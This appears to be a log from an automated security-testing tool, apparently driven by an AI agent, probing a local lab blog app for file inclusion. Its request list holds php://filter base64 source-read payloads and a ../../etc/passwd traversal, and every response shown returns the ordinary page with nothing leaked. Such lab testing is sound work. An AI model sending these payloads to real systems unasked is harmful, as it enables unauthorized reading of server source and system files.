# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: php_filter_source_read
- **Call ID**: 3JOLDNu7hYen1BNv1vMYkYZjHFr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32771
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 4096
method: GET
paths: |-
    /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex
    /?category=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Findex
    /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php
    /index.php?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex
    /?category=..%2F..%2Fetc%2Fpasswd
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/5] /?category=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Findex -> Status: 200, Size: 1515 bytes
[info] [5/5] /?category=..%2F..%2Fetc%2Fpasswd -> Status: 200, Size: 1515 bytes
[info] [4/5] /index.php?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex -> Status: 200, Size: 5630 bytes
[info] [3/5] /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php -> Status: 200, Size: 1515 bytes
[info] [1/5] /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex -> Status: 200, Size: 1515 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3063698303.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /?category=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Findex
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:50:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


--- Request #5 ---
Path: /?category=..%2F..%2Fetc%2Fpasswd
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:50:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


--- Request #4 ---
Path: /index.php?page=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex
Status: 200
Size: 5630 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:50:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5630


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <div class='post'>
                    <h2>The Magic of Morning Dew</h2>
                    <p>Category: Nature</p>
                    <img src='images/morning-dew.jpg' alt='The Magic of Morning Dew' style='width:200px;height:200px;'/>
                    <p>Experience the serene beauty of morning dew as it glistens on the fresh green leaves, transforming the ordinary garden into a sparkling jewel under the sunrise....</p>
                </div><div class='post'>
                    <h2>Sunset Serenades</h2>
                    <p>Category: Nature</p>
                    <img src='images/sunset.jpg' alt='Sunset Serenades' style='width:200px;height:200px;'/>
                    <p>As the sun sets, the sky turns a palette of deep oranges, fiery reds, and calming purples, offering a perfect backdrop for an evening under the stars....</p>
                </div><div class='post'>
                    <h2>Forest Whisperings</h2>
                    <p>Category: Nature</p>
                    <img src='images/forest.jpg' alt='Forest Whisperings' style='width:200px;height:200px;'/>
                    <p>Walking through the forest, one can hear the whispers of ancient trees, rustling leaves telling tales of old in the crisp, clean air....</p>
                </div><div class='post'>
                    <h2>Decoding Tech Trends</h2>
                    <p>Category: Tech</p>
                    <img src='images/tech-trends.jpg' alt='Decoding Tech Trends' style='width:200px;height:200px;'/>
                    <p>An analysis of emerging technology trends that will shape our future, from AI advancements to the rise of quantum computing....</p>
                </div><div class='post'>
                    <h2>The Future of Robotics</h2>
                    <p>Category: Tech</p>
                    <img src='images/robotics.jpg' alt='The Future of Robotics' style='width:200px;height:200px;'/>
                    <p>Exploring the potential impacts of robotics in various industries, and how they are set to revolutionize efficiency and productivity....</p>
                </div><div class='post'>
                    <h2>Mediterranean Diet Secrets</h2>
                    <p>Category: Cooking</p>
                    <img src='images/mediterranean-diet.jpg' alt='Mediterranean Diet Secrets' style='width:200px;height:200px;'/>
                    <p>Unlock the longevity secrets of the Mediterranean diet a
... (truncated)

--- Request #3 ---
Path: /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:50:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>


--- Request #1 ---
Path: /?category=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex
Status: 200
Size: 1515 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 02:50:48 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1515


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blog Home</title>
    <link rel="stylesheet" href="styles.css">
</head>
<body>
<div class="container">
    <h1>Welcome to Our Blog</h1>


    <form action="" method="GET">
        <label for="category">Choose a category:</label>
        <select name="category" id="category" onchange="this.form.submit()">
            <option value="">All Categories</option>        
            <br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Nature' >Nature</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Tech' >Tech</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Cooking' >Cooking</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Photography' >Photography</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Health' >Health</option><br />
<b>Notice</b>:  Undefined variable: category in <b>/var/www/html/index.php</b> on line <b>28</b><br />
<option value='Secret' >Secret</option>        </select>
    </form>

    <p>No posts found.</p></div>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /?category=php%3A%2F%2Ffilter%2Fread%3Dconver...   200      1515      
[info] 5      /?category=..%2F..%2Fetc%2Fpasswd                  200      1515      
[info] 4      /index.php?page=php%3A%2F%2Ffilter%2Fconvert....   200      5630      
[info] 3      /?category=php%3A%2F%2Ffilter%2Fconvert.base6...   200      1515      
[info] 1      /?category=php%3A%2F%2Ffilter%2Fconvert.base6...   200      1515      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
